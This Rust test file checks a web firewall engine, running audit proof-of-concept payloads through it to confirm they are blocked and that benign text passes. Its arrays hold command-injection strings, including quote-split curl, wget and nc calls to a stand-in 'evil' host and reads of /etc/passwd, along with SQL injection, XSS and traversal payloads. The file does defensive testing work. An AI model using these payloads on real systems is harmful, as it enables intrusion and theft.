//! Engine-level regression tests for two Lane 1 signature gaps: command
//! injection by quote splitting or a short command behind a lone pipe or a
//! newline, and the SQL / XSS / traversal shapes Lane 1 did not recognise in a
//! body that CRS does not parse.
//!
//! Every request goes through the real `WafEngine` (`inspect_with_state` for a
//! query string, `inspect_body_with_state` for a body) with the shipped
//! `configs/default.toml`, CRS loaded, and a benign browser `User-Agent`, so the
//! default-config guards in front of the content checks run as they do in
//! production. Bodies are walked in the gateway's inspection windows (64 KiB,
//! 4 KiB overlap, declared `Content-Length` on every window).
//!
//! CRS reads a `text/plain` body only where the structured-body scanner sniffs
//! it as JSON or XML (its first significant byte is `{`, `[` or `<`);
//! otherwise Lane 1 is the only blocking layer that reads it. That is why the
//! body cases matter. The benign rows go through the engine with CRS off for
//! the host, so they check Lane 1 and the engine's other layers, not CRS.
//!
//! The payload lists keep the audit proof-of-concept inputs verbatim. The
//! rows of the later security review live in `tests/fixtures/lane1/*.tsv`, one
//! row per line: `<scope>\t<verdict>\t<input>`, where the scope is `query`
//! (the raw value of a `host` query parameter), `text/plain` (the body shapes
//! of [`text_plain_bodies`]), `form` (a `host=` form body), `json` (the
//! input as a whole `application/json` body), `path` (the request path) or
//! `header` (the value of a `Referer` header, percent-encoded only when it
//! holds a CR or LF, which a header cannot carry raw), the
//! verdict is `block` or `pass`, and the input is a Rust string literal (`\n`,
//! `\r`, `\t`, `\"`, `\'`, `\\` and `\u{…}` escapes). Lines starting with `#`
//! are comments.

// Each request's verdict is printed: the per-row output is the evidence a
// red or green run leaves behind.
#![allow(clippy::print_stdout)]

use std::collections::HashMap;
use std::net::IpAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::Instant;

use bytes::Bytes;
use waf_common::config::load_config;
use waf_common::{HostConfig, RequestCtx, WafAction, WafDecision};
use waf_engine::checks::content_security::Lane2Clock;
use waf_engine::checks::{Check, DirTraversalCheck, RceCheck, SqlInjectionCheck, XssCheck};
use waf_engine::{RuntimeContentSecurityConfig, WafEngine, WafEngineConfig};
use waf_storage::Database;

type TestResult = Result<(), Box<dyn std::error::Error>>;

const BROWSER_UA: &str = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 \
                          (KHTML, like Gecko) Chrome/120.0 Safari/537.36";

/// The gateway's body inspection window and its overlap.
const WINDOW: usize = 64 * 1024;
const OVERLAP: usize = 4 * 1024;

/// Command-injection rows that bypassed every blocking layer in the query
/// string at the audited commit (verification table for MF-11, plus the two
/// extra quote-split rows of the same proof of concept). Each is the raw value
/// of a `host` parameter.
const RCE_BYPASS_ROWS: &[&str] = &[
    "127.0.0.1|id",
    "127.0.0.1\nid",
    "127.0.0.1;w'h'oami",
    "127.0.0.1;wh'o'ami",
    "127.0.0.1;u'n'ame -a",
    "127.0.0.1;c'u'rl http://evil/x",
    "127.0.0.1;w'g'et http://evil/x",
    "127.0.0.1;n'c' evil 9001",
];

/// Rows of the same table that were already blocked in the query string and
/// must stay blocked.
const RCE_BLOCKED_ROWS: &[&str] = &[
    "127.0.0.1;whoami",
    "127.0.0.1|whoami",
    "127.0.0.1;id",
    "127.0.0.1\nwhoami",
    "127.0.0.1;w\"h\"oami",
    "127.0.0.1;'whoami'",
    "127.0.0.1;cat /etc/passwd",
    "127.0.0.1;b'a'sh -c x",
    "127.0.0.1;c'a't /etc/passwd",
];

/// Payloads Lane 1 missed in a `text/plain` body (MF-36). CRS blocks all of
/// them in a query string; in a body CRS does not parse, nothing did.
const SIGNATURE_GAP_PAYLOADS: &[&str] = &[
    "-1 UNION ALL SELECT username,password FROM users",
    "-1 union(select password from users)",
    "x' or'1'='1",
    "1 or 1=1",
    "<details open ontoggle=alert(1)>",
    "<a onpointerover=alert(1)>x</a>",
    "<input autofocus onfocusin=alert(1)>",
    "..;/..;/WEB-INF/web.xml",
];

/// Ordinary text near the new Lane 1 patterns: prose that says "union",
/// "select", "or", attribute-like words that start with `on`, ellipses next to
/// a semicolon, shell-flavoured but non-injected text, field lists with pipes,
/// multi-line lists, and pretty-printed JSON whose keys are command names.
/// None of these may block, through the engine or at any Lane 1 detector.
const BENIGN_CORPUS: &[&str] = &[
    "The European Union all but selected a new trade policy this week.",
    "Our credit union offers union membership to all employees; select a plan below.",
    "Union members can select a plan at the front desk.",
    "Choose tea or coffee; both are free.",
    "Pick 1 or 2 options from the list.",
    "Rating: 4 or 5 stars, where 5 = excellent.",
    "Tom's car or Anne's bike, whichever is closer.",
    "If x or y = 0 the loop stops.",
    "Finish onboarding=true before the trial ends.",
    "onboarding=complete&online=1&ongoing=yes",
    r#"{"onboarding":"done","online":true,"onset":"2026-01-01"}"#,
    "<p>Finish your onboarding = done</p>",
    "<b>Status</b> online = true",
    "if (a <b) { onDone = cb; }",
    "<div data-onboarding=\"step-1\" class=\"card\">Welcome</div>",
    "<amp-img on=\"tap:lightbox\" src=\"a.jpg\"></amp-img>",
    "Wait...; then try again",
    "values range over 1..;2 in the old syntax",
    "loading..; please hold",
    "sort=name|id",
    r#"{"filter":"type|id|name"}"#,
    r#"{"encoding":"hex|base64","charset":"utf-8"}"#,
    "| id | name | php | ruby |\n|----|----|----|----|",
    "Skills:\npython\nruby\nperl",
    "Hi team,\ncurl is failing on the build box\nthanks",
    "Hello\ncat food is on sale",
    "metadata:\n  id: 5\n  name: demo",
    "{\n  \"sep\": \";\",\n  \"id\": 42,\n  \"curl\": true\n}",
    "{\n  \"host\": \"10.0.0.1\",\n  \"id\": 7,\n  \"ls\": [1, 2]\n}",
    r#"{"delimiter":";","id":42}"#,
    "Steps to reproduce:\ncd /srv/app\nls -la\nthen open the page",
    "It's the user's choice; I'd say 'yes'.",
    "He said \"hello\"; she said 'bye'.",
    r#"{"title":"Don't panic","note":"it's \"fine\"; really"}"#,
    "\"name\";\"id\";\"email\"\n\"Ann\";\"7\";\"ann@example.org\"",
    "\"Name\";\"id\";\"O'Brien\"",
    "ok; i'd say yes",
    "Sure; i'd love to, it's fine",
    "rock'n'roll; it's fine",
];

/// A clock that never moves, for the Lane 1 deadline (`LANE1-002`, B53 D5):
/// the verdicts below must not depend on how loaded the test host is.
fn frozen_lane1_clock() -> Lane2Clock {
    let frozen = Instant::now();
    Lane2Clock::from_fn(move || frozen)
}

fn build_engine() -> Result<Arc<WafEngine>, Box<dyn std::error::Error>> {
    std::env::set_current_dir(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../.."))?;
    let cfg = load_config("configs/default.toml")?;
    let mut content_security = RuntimeContentSecurityConfig::compile(&cfg.content_security)?;
    content_security.lane1_clock = frozen_lane1_clock();
    let engine = Arc::new(WafEngine::new(
        Arc::new(Database::connect_lazy_for_tests()?),
        WafEngineConfig {
            content_security,
            owasp: cfg.owasp.clone(),
            audit_log: cfg.audit_log,
            ..WafEngineConfig::default()
        },
    ));
    assert!(engine.owasp_check().rule_count() > 100, "CRS must be loaded");
    Ok(engine)
}

/// A fresh client address per request, so the per-IP rate limiter never
/// decides a verdict in these tests.
fn next_client_ip() -> IpAddr {
    static NEXT: AtomicU32 = AtomicU32::new(1);
    let n = NEXT.fetch_add(1, Ordering::Relaxed);
    let [_, a, b, c] = n.to_be_bytes();
    IpAddr::from([10, a, b, c])
}

fn host() -> Arc<HostConfig> {
    Arc::new(HostConfig {
        code: "h1".into(),
        host: "example.com".into(),
        guard_status: true,
        ..HostConfig::default()
    })
}

/// [`host`] with CRS off: every other layer, Lane 1 included, still runs, so
/// a block is never a CRS one.
fn host_without_crs() -> Arc<HostConfig> {
    let mut host = Arc::unwrap_or_clone(host());
    host.defense_config.owasp_set = false;
    Arc::new(host)
}

fn base_ctx(method: &str, path: &str, query: String, headers: HashMap<String, String>) -> RequestCtx {
    RequestCtx {
        req_id: "lane1-gaps".into(),
        client_ip: next_client_ip(),
        client_port: 0,
        method: method.into(),
        host: "example.com".into(),
        port: 80,
        path: path.into(),
        query,
        headers,
        body_preview: Bytes::new(),
        content_length: 0,
        is_tls: false,
        host_config: host(),
        geo: None,
    }
}

/// Percent-encode everything but the RFC 3986 unreserved set, as a client
/// would put the value on the wire.
fn pct(raw: &str) -> String {
    raw.bytes()
        .map(|b| {
            if b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b'_' | b'~') {
                char::from(b).to_string()
            } else {
                format!("%{b:02X}")
            }
        })
        .collect()
}

#[derive(Debug)]
struct Verdict {
    blocked: bool,
    rule: String,
}

impl Verdict {
    fn from_decision(d: &WafDecision) -> Self {
        Self {
            blocked: matches!(d.action, WafAction::Block { .. } | WafAction::Redirect { .. }),
            rule: d.result.as_ref().map_or_else(
                || "-".into(),
                |r| r.rule_id.clone().unwrap_or_else(|| r.rule_name.clone()),
            ),
        }
    }

    /// Blocked, and by a content detector (Lane 1 or CRS), not by a guard
    /// that would block the request for an unrelated reason.
    fn blocked_by_content_rule(&self) -> bool {
        self.blocked
            && ["RCE-", "SQLI-", "XSS-", "TRAV-", "CRS-"]
                .iter()
                .any(|p| self.rule.starts_with(p))
    }

    /// Blocked by a Lane 1 detector.
    fn blocked_by_lane1_rule(&self) -> bool {
        self.blocked
            && ["RCE-", "SQLI-", "XSS-", "TRAV-"]
                .iter()
                .any(|p| self.rule.starts_with(p))
    }
}

/// Header-phase verdict for `GET /ping?<query>`.
async fn query_verdict(engine: &WafEngine, query: String) -> Verdict {
    query_verdict_on(engine, &host(), query).await
}

/// [`query_verdict`] for a request to `host`.
async fn query_verdict_on(engine: &WafEngine, host: &Arc<HostConfig>, query: String) -> Verdict {
    let mut headers = HashMap::new();
    headers.insert("user-agent".into(), BROWSER_UA.into());
    let mut ctx = base_ctx("GET", "/ping", query, headers);
    ctx.host_config = Arc::clone(host);
    let mut state = engine.new_content_inspection_state();
    let d = engine.inspect_with_state(&mut ctx, &mut state).await;
    Verdict::from_decision(&d)
}

/// Body-phase verdict for a `POST` whose body is walked in the gateway's
/// windows, with one Lane 2 budget shared across them. The first blocking
/// window decides, as in the gateway.
async fn body_verdict(engine: &WafEngine, content_type: &str, body: &[u8]) -> Verdict {
    body_verdict_on(engine, &host(), content_type, body).await
}

/// [`body_verdict`] for a request to `host`.
async fn body_verdict_on(engine: &WafEngine, host: &Arc<HostConfig>, content_type: &str, body: &[u8]) -> Verdict {
    let mut state = engine.new_content_inspection_state();
    let client_ip = next_client_ip();
    let mut pos = 0usize;
    let mut last = Verdict {
        blocked: false,
        rule: "-".into(),
    };
    while pos < body.len() {
        let start = pos.saturating_sub(OVERLAP);
        let end = (pos + WINDOW).min(body.len());
        let mut headers = HashMap::new();
        headers.insert("user-agent".into(), BROWSER_UA.into());
        headers.insert("content-type".into(), content_type.into());
        headers.insert("content-length".into(), body.len().to_string());
        let mut ctx = base_ctx("POST", "/api/v1/items", String::new(), headers);
        ctx.client_ip = client_ip;
        ctx.host_config = Arc::clone(host);
        ctx.body_preview = Bytes::copy_from_slice(body.get(start..end).unwrap_or_default());
        ctx.content_length = body.len() as u64;
        let d = engine.inspect_body_with_state(&mut ctx, &mut state).await;
        last = Verdict::from_decision(&d);
        if last.blocked {
            return last;
        }
        pos = end;
    }
    last
}

/// The `text/plain` shapes a value can take: the bare value, a `key=value`
/// line, and the JSON-in-`text/plain` wrapper of the proof of concept (only
/// where JSON encoding leaves the payload byte-identical).
fn text_plain_bodies(raw: &str) -> Vec<String> {
    let mut bodies = vec![raw.to_string(), format!("host={raw}")];
    let wrapped = format!(r#"{{"q":"{raw}"}}"#);
    if !raw.contains(['"', '\\', '\n', '\r']) {
        bodies.push(wrapped);
    }
    bodies
}

fn report(failures: &[String], what: &str) {
    for f in failures {
        println!("{f}");
    }
    assert!(failures.is_empty(), "{} {what}", failures.len());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn rce_bypass_rows_block_in_the_query_string() -> TestResult {
    let engine = build_engine()?;
    let mut failures = Vec::new();
    for raw in RCE_BYPASS_ROWS {
        let v = query_verdict(&engine, format!("host={}", pct(raw))).await;
        println!("[query] {raw:?} -> blocked={} rule={}", v.blocked, v.rule);
        if !v.blocked_by_content_rule() {
            failures.push(format!("NOT BLOCKED in query: {raw:?} ({v:?})"));
        }
    }
    report(&failures, "command-injection row(s) still bypass in the query string");
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn rce_bypass_rows_block_in_a_text_plain_body() -> TestResult {
    let engine = build_engine()?;
    let mut failures = Vec::new();
    for raw in RCE_BYPASS_ROWS {
        for body in text_plain_bodies(raw) {
            let v = body_verdict(&engine, "text/plain", body.as_bytes()).await;
            println!("[text/plain] {body:?} -> blocked={} rule={}", v.blocked, v.rule);
            if !v.blocked_by_content_rule() {
                failures.push(format!("NOT BLOCKED in text/plain body: {body:?} ({v:?})"));
            }
        }
    }
    report(&failures, "command-injection body(ies) still bypass");
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn rce_rows_blocked_before_stay_blocked() -> TestResult {
    let engine = build_engine()?;
    let mut failures = Vec::new();
    for raw in RCE_BLOCKED_ROWS {
        let v = query_verdict(&engine, format!("host={}", pct(raw))).await;
        println!("[query] {raw:?} -> blocked={} rule={}", v.blocked, v.rule);
        if !v.blocked_by_content_rule() {
            failures.push(format!("REGRESSION in query: {raw:?} ({v:?})"));
        }
        for body in text_plain_bodies(raw) {
            let v = body_verdict(&engine, "text/plain", body.as_bytes()).await;
            println!("[text/plain] {body:?} -> blocked={} rule={}", v.blocked, v.rule);
            if !v.blocked_by_content_rule() {
                failures.push(format!("NOT BLOCKED in text/plain body: {body:?} ({v:?})"));
            }
        }
    }
    report(&failures, "previously blocked command-injection request(s) not blocked");
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn signature_gap_payloads_block_in_a_text_plain_body() -> TestResult {
    let engine = build_engine()?;
    let mut failures = Vec::new();
    for raw in SIGNATURE_GAP_PAYLOADS {
        for body in text_plain_bodies(raw) {
            let v = body_verdict(&engine, "text/plain", body.as_bytes()).await;
            println!("[text/plain] {body:?} -> blocked={} rule={}", v.blocked, v.rule);
            if !v.blocked_by_content_rule() {
                failures.push(format!("NOT BLOCKED in text/plain body: {body:?} ({v:?})"));
            }
        }
        // CRS already blocked these in a query string; that must not change.
        let v = query_verdict(&engine, format!("q={}", pct(raw))).await;
        println!("[query] {raw:?} -> blocked={} rule={}", v.blocked, v.rule);
        if !v.blocked_by_content_rule() {
            failures.push(format!("REGRESSION in query: {raw:?} ({v:?})"));
        }
    }
    report(&failures, "signature-gap request(s) not blocked");
    Ok(())
}

/// The corpus through the engine with CRS off for the host: no Lane 1
/// detector, and no other layer of the engine, may block it. CRS is out of
/// scope: it reads a sniffed `text/plain` body as it reads one sent under the
/// JSON or XML type, and its paranoia-level-1 rules match some of this prose
/// (941120 on `onboarding = done` in markup), as they do under those types.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn benign_corpus_is_not_blocked_by_the_engine() -> TestResult {
    let engine = build_engine()?;
    let without_crs = host_without_crs();
    let mut failures = Vec::new();
    for text in BENIGN_CORPUS {
        let v = body_verdict_on(&engine, &without_crs, "text/plain", text.as_bytes()).await;
        if v.blocked {
            failures.push(format!("FALSE POSITIVE in text/plain body: {text:?} ({v:?})"));
        }
    }
    report(&failures, "benign body(ies) blocked");
    Ok(())
}

/// Control for the benign engine tests: the host they use, with CRS off,
/// still blocks every signature-gap payload in Lane 1.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn lane1_still_blocks_on_the_host_without_crs() -> TestResult {
    let engine = build_engine()?;
    let without_crs = host_without_crs();
    let mut failures = Vec::new();
    for raw in SIGNATURE_GAP_PAYLOADS {
        for body in text_plain_bodies(raw) {
            let v = body_verdict_on(&engine, &without_crs, "text/plain", body.as_bytes()).await;
            println!(
                "[text/plain, CRS off] {body:?} -> blocked={} rule={}",
                v.blocked, v.rule
            );
            if !v.blocked_by_lane1_rule() {
                failures.push(format!("NOT BLOCKED in Lane 1 with CRS off: {body:?} ({v:?})"));
            }
        }
    }
    report(&failures, "signature-gap body(ies) not blocked in Lane 1 with CRS off");
    Ok(())
}

/// The same corpus at each Lane 1 detector directly, as a body and as a query
/// value, so a false positive is attributed to the detector that raised it
/// even where another layer would have let it through.
#[test]
fn benign_corpus_passes_every_lane1_detector() {
    let failures = lane1_false_positives(BENIGN_CORPUS.iter().copied());
    report(&failures, "benign input(s) raised a Lane 1 detection");
}

/// Every Lane 1 detection `texts` raise, as a body and as a query value.
fn lane1_false_positives<'a>(texts: impl Iterator<Item = &'a str>) -> Vec<String> {
    let checks: [(&str, Box<dyn Check>); 4] = [
        ("sqli", Box::new(SqlInjectionCheck::new())),
        ("xss", Box::new(XssCheck::new())),
        ("rce", Box::new(RceCheck::new())),
        ("traversal", Box::new(DirTraversalCheck::new())),
    ];
    let mut failures = Vec::new();
    for text in texts {
        let mut as_body = base_ctx("POST", "/api/v1/items", String::new(), HashMap::new());
        as_body.body_preview = Bytes::copy_from_slice(text.as_bytes());
        as_body.content_length = text.len() as u64;
        let as_query = base_ctx("GET", "/search", format!("q={}", pct(text)), HashMap::new());
        for (name, check) in &checks {
            for (surface, ctx) in [("body", &as_body), ("query", &as_query)] {
                if let Some(hit) = check.check(ctx) {
                    failures.push(format!(
                        "FALSE POSITIVE {name} in {surface}: {text:?} -> {:?} {}",
                        hit.rule_id, hit.detail
                    ));
                }
            }
        }
    }
    failures
}

// ── Security review rows (fixtures) ─────────────────────────────────────────

const QUOTED_COMMAND_WORD: &str = include_str!("fixtures/lane1/quoted_command_word.tsv");
const LINE_BREAK_PADDING: &str = include_str!("fixtures/lane1/line_break_padding.tsv");
const XSS_UNQUOTED_ATTRIBUTE_VALUE: &str = include_str!("fixtures/lane1/xss_unquoted_attribute_value.tsv");
const TRAVERSAL_LONG_PATH_PARAMETER: &str = include_str!("fixtures/lane1/traversal_long_path_parameter.tsv");
const SHELL_EXPANSION_SPLIT: &str = include_str!("fixtures/lane1/shell_expansion_split.tsv");
const BENIGN_NEAR_MISSES: &str = include_str!("fixtures/lane1/benign_near_misses.tsv");
const COMMAND_BEHIND_A_BLANK_HEAD: &str = include_str!("fixtures/lane1/command_behind_a_blank_head.tsv");
const COMMAND_BEHIND_A_PREFIX: &str = include_str!("fixtures/lane1/command_behind_a_prefix.tsv");
const COMMAND_PLAIN_BEHIND_A_PREFIX: &str = include_str!("fixtures/lane1/command_plain_behind_a_prefix.tsv");
const COMMAND_BEHIND_MANY_PREFIXES: &str = include_str!("fixtures/lane1/command_behind_many_prefixes.tsv");
const COMMAND_BEHIND_A_PADDED_SEPARATOR: &str = include_str!("fixtures/lane1/command_behind_a_padded_separator.tsv");
const COMMAND_BEHIND_A_RUNNER_WORD: &str = include_str!("fixtures/lane1/command_behind_a_runner_word.tsv");
const BRACE_BUILT_COMMAND_WORD: &str = include_str!("fixtures/lane1/brace_built_command_word.tsv");

/// Where a fixture row's input goes.
#[derive(Debug, Clone, Copy)]
enum Scope {
    Query,
    TextPlain,
    Form,
    Json,
    Path,
    Header,
}

#[derive(Debug)]
struct Row {
    line: usize,
    scope: Scope,
    block: bool,
    input: String,
}

/// The rows of one fixture; any malformed line is an error naming it.
fn parse_rows(fixture: &str) -> Result<Vec<Row>, String> {
    let mut rows = Vec::new();
    for (k, text) in fixture.lines().enumerate() {
        let line = k + 1;
        if text.is_empty() || text.starts_with('#') {
            continue;
        }
        let mut fields = text.split('\t');
        let (Some(scope), Some(verdict), Some(literal), None) =
            (fields.next(), fields.next(), fields.next(), fields.next())
        else {
            return Err(format!("line {line}: expected three tab-separated fields: {text:?}"));
        };
        let scope = match scope {
            "query" => Scope::Query,
            "text/plain" => Scope::TextPlain,
            "form" => Scope::Form,
            "json" => Scope::Json,
            "path" => Scope::Path,
            "header" => Scope::Header,
            other => return Err(format!("line {line}: unknown scope {other:?}")),
        };
        let block = match verdict {
            "block" => true,
            "pass" => false,
            other => return Err(format!("line {line}: unknown verdict {other:?}")),
        };
        let input = unescape(literal).map_err(|e| format!("line {line}: {e}"))?;
        rows.push(Row {
            line,
            scope,
            block,
            input,
        });
    }
    if rows.is_empty() {
        return Err("fixture has no rows".into());
    }
    Ok(rows)
}

/// The value of a double-quoted Rust string literal with simple escapes.
fn unescape(literal: &str) -> Result<String, String> {
    let inner = literal
        .strip_prefix('"')
        .and_then(|rest| rest.strip_suffix('"'))
        .ok_or_else(|| format!("not a quoted literal: {literal:?}"))?;
    let mut out = String::with_capacity(inner.len());
    let mut chars = inner.chars();
    while let Some(c) = chars.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        out.push(match chars.next() {
            Some('n') => '\n',
            Some('r') => '\r',
            Some('t') => '\t',
            Some(e @ ('"' | '\'' | '\\')) => e,
            Some('u') => unicode_escape(&mut chars).ok_or_else(|| format!("bad \\u{{…}} escape in {literal:?}"))?,
            other => return Err(format!("unsupported escape {other:?} in {literal:?}")),
        });
    }
    Ok(out)
}

/// The character of a `\u{…}` escape whose `\u` has been consumed.
fn unicode_escape(chars: &mut std::str::Chars<'_>) -> Option<char> {
    if chars.next() != Some('{') {
        return None;
    }
    let mut hex = String::new();
    for c in chars.by_ref() {
        if c == '}' {
            return u32::from_str_radix(&hex, 16).ok().and_then(char::from_u32);
        }
        hex.push(c);
    }
    None
}

/// Every engine verdict a row's scope stands for, for requests to `host`,
/// labelled for the output.
async fn row_verdicts(engine: &WafEngine, host: &Arc<HostConfig>, row: &Row) -> Vec<(String, Verdict)> {
    let raw = row.input.as_str();
    match row.scope {
        Scope::Query => vec![(
            format!("query host={raw:?}"),
            query_verdict_on(engine, host, format!("host={}", pct(raw))).await,
        )],
        Scope::TextPlain => {
            let mut out = Vec::new();
            for body in text_plain_bodies(raw) {
                let v = body_verdict_on(engine, host, "text/plain", body.as_bytes()).await;
                out.push((format!("text/plain {body:?}"), v));
            }
            out
        }
        Scope::Form => {
            let body = format!("host={}", pct(raw));
            let v = body_verdict_on(engine, host, "application/x-www-form-urlencoded", body.as_bytes()).await;
            vec![(format!("form host={raw:?}"), v)]
        }
        Scope::Json => {
            let v = body_verdict_on(engine, host, "application/json", raw.as_bytes()).await;
            vec![(format!("application/json {raw:?}"), v)]
        }
        Scope::Path => {
            let mut headers = HashMap::new();
            headers.insert("user-agent".into(), BROWSER_UA.into());
            let mut ctx = base_ctx("GET", raw, String::new(), headers);
            ctx.host_config = Arc::clone(host);
            let mut state = engine.new_content_inspection_state();
            let d = engine.inspect_with_state(&mut ctx, &mut state).await;
            vec![(format!("path {raw:?}"), Verdict::from_decision(&d))]
        }
        Scope::Header => {
            let value = if raw.contains(['\r', '\n']) {
                pct(raw)
            } else {
                raw.to_string()
            };
            let mut headers = HashMap::new();
            headers.insert("user-agent".into(), BROWSER_UA.into());
            headers.insert("referer".into(), value.clone());
            let mut ctx = base_ctx("GET", "/ping", String::new(), headers);
            ctx.host_config = Arc::clone(host);
            let mut state = engine.new_content_inspection_state();
            let d = engine.inspect_with_state(&mut ctx, &mut state).await;
            vec![(format!("referer {value:?}"), Verdict::from_decision(&d))]
        }
    }
}

/// Drive every row of `fixture` through the engine and fail on any row whose
/// verdict differs from the expected one: a `block` row must be blocked by a
/// content rule, a `pass` row must not be blocked at all.
async fn check_fixture(name: &str, fixture: &str) -> TestResult {
    check_fixture_on(name, fixture, &host()).await
}

/// [`check_fixture`] for requests to `host`.
async fn check_fixture_on(name: &str, fixture: &str, host: &Arc<HostConfig>) -> TestResult {
    let engine = build_engine()?;
    let rows = parse_rows(fixture).map_err(|e| format!("{name}: {e}"))?;
    let mut failures = Vec::new();
    for row in &rows {
        for (label, v) in row_verdicts(&engine, host, row).await {
            println!("[{name}:{}] {label} -> blocked={} rule={}", row.line, v.blocked, v.rule);
            if row.block && !v.blocked_by_content_rule() {
                failures.push(format!("NOT BLOCKED {name}:{}: {label} ({v:?})", row.line));
            } else if !row.block && v.blocked {
                failures.push(format!("FALSE POSITIVE {name}:{}: {label} ({v:?})", row.line));
            }
        }
    }
    report(&failures, &format!("request(s) of {name} with the wrong verdict"));
    Ok(())
}

/// Every `block` row of `fixture` is blocked by a Lane 1 rule on the host
/// with CRS off, so the verdict does not rest on CRS in any scope.
async fn check_fixture_in_lane1(name: &str, fixture: &str) -> TestResult {
    let engine = build_engine()?;
    let without_crs = host_without_crs();
    let rows = parse_rows(fixture).map_err(|e| format!("{name}: {e}"))?;
    let mut failures = Vec::new();
    for row in rows.iter().filter(|row| row.block) {
        for (label, v) in row_verdicts(&engine, &without_crs, row).await {
            println!(
                "[{name}:{}, CRS off] {label} -> blocked={} rule={}",
                row.line, v.blocked, v.rule
            );
            if !v.blocked_by_lane1_rule() {
                failures.push(format!("NOT BLOCKED in Lane 1 {name}:{}: {label} ({v:?})", row.line));
            }
        }
    }
    report(
        &failures,
        &format!("request(s) of {name} not blocked in Lane 1 with CRS off"),
    );
    Ok(())
}

/// Review finding 1: `;'curl' http://…` and the like.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn quoted_command_word_rows_block() -> TestResult {
    check_fixture("quoted_command_word", QUOTED_COMMAND_WORD).await
}

/// Review finding 2: `127.0.0.1 \n\nid` and the like.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn line_break_padding_rows_block() -> TestResult {
    check_fixture("line_break_padding", LINE_BREAK_PADDING).await
}

/// Review finding 3: `<details open title=; ontoggle=…>` and the like.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn xss_unquoted_attribute_value_rows_block() -> TestResult {
    check_fixture("xss_unquoted_attribute_value", XSS_UNQUOTED_ATTRIBUTE_VALUE).await
}

/// Review finding 4: `..;<65 or more bytes>/`, in a value and in the path.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn traversal_long_path_parameter_rows_block() -> TestResult {
    check_fixture("traversal_long_path_parameter", TRAVERSAL_LONG_PATH_PARAMETER).await
}

/// Review finding 5: `w$@hoami`, `who$()ami`, `wh$'o'ami` and the like.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn shell_expansion_split_rows_block() -> TestResult {
    check_fixture("shell_expansion_split", SHELL_EXPANSION_SPLIT).await
}

/// Regression audit RA-02 (B57): a command behind a head that holds blanks,
/// option flags or quotes (`8.8.8.8 -c1;w'h'oami`, `a b|id`), in every scope.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_behind_a_blank_head_rows_block() -> TestResult {
    check_fixture("command_behind_a_blank_head", COMMAND_BEHIND_A_BLANK_HEAD).await
}

/// B109: a command word hidden by shell quoting, an escape or an ANSI-C quote
/// behind a subshell, a brace group, `!`, assignments, redirections or a
/// prefix word (`127.0.0.1;(w'g'et …)`, `x;time c'u'rl …`), and a command
/// word behind a separator that a leading backslash, an ANSI-C quote or a
/// quote around the whole word hides, in every scope.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_behind_a_prefix_rows_block() -> TestResult {
    check_fixture("command_behind_a_prefix", COMMAND_BEHIND_A_PREFIX).await
}

/// The same rows with CRS off for the host: Lane 1 blocks each of them on
/// its own, the query string and the JSON member included.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_behind_a_prefix_rows_block_in_lane1() -> TestResult {
    check_fixture_in_lane1("command_behind_a_prefix", COMMAND_BEHIND_A_PREFIX).await
}

/// B111: shape 8's command written plainly behind a subshell, a brace group,
/// `!`, assignments, redirections or a prefix word (`127.0.0.1;(curl …)`,
/// `x;time id`, `x;x=1 id -u`), behind each of shape 8's separators and
/// heads, and shapes 4 and 5's command behind their own heads
/// (`127.0.0.1|(id -u)`, `127.0.0.1\n(cat …)`), in every scope.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_plain_behind_a_prefix_rows_block() -> TestResult {
    check_fixture("command_plain_behind_a_prefix", COMMAND_PLAIN_BEHIND_A_PREFIX).await
}

/// The same rows with CRS off for the host: Lane 1 blocks each of them on
/// its own, the query string and the JSON member included.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_plain_behind_a_prefix_rows_block_in_lane1() -> TestResult {
    check_fixture_in_lane1("command_plain_behind_a_prefix", COMMAND_PLAIN_BEHIND_A_PREFIX).await
}

/// B114: a command behind a long run of prefixes, read at any count and
/// length: many prefixes, long prefixes, or prefixes that hold many separator
/// chars (`x;x=1 … id`, `x;( ( … id ) )`, `x;2>&1 … id`), a redirection whose
/// descriptor is a name in braces, a brace expansion glued to a command in a
/// subshell, and prefixes read through text that is no shell command line
/// elsewhere, in every scope.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_behind_many_prefixes_rows_block() -> TestResult {
    check_fixture("command_behind_many_prefixes", COMMAND_BEHIND_MANY_PREFIXES).await
}

/// The same rows with CRS off for the host: Lane 1 blocks each of them on
/// its own, the query string and the JSON member included.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_behind_many_prefixes_rows_block_in_lane1() -> TestResult {
    check_fixture_in_lane1("command_behind_many_prefixes", COMMAND_BEHIND_MANY_PREFIXES).await
}

/// RCE-001 shape 14 (B115): a command with a command-like argument behind a
/// separator run with blanks in front of it, in every scope.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_behind_a_padded_separator_rows_block() -> TestResult {
    check_fixture("command_behind_a_padded_separator", COMMAND_BEHIND_A_PADDED_SEPARATOR).await
}

/// The same rows with CRS off for the host: Lane 1 blocks each on its own.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn command_behind_a_padded_separator_rows_block_in_lane1() -> TestResult {
    check_fixture_in_lane1("command_behind_a_padded_separator", COMMAND_BEHIND_A_PADDED_SEPARATOR).await
}

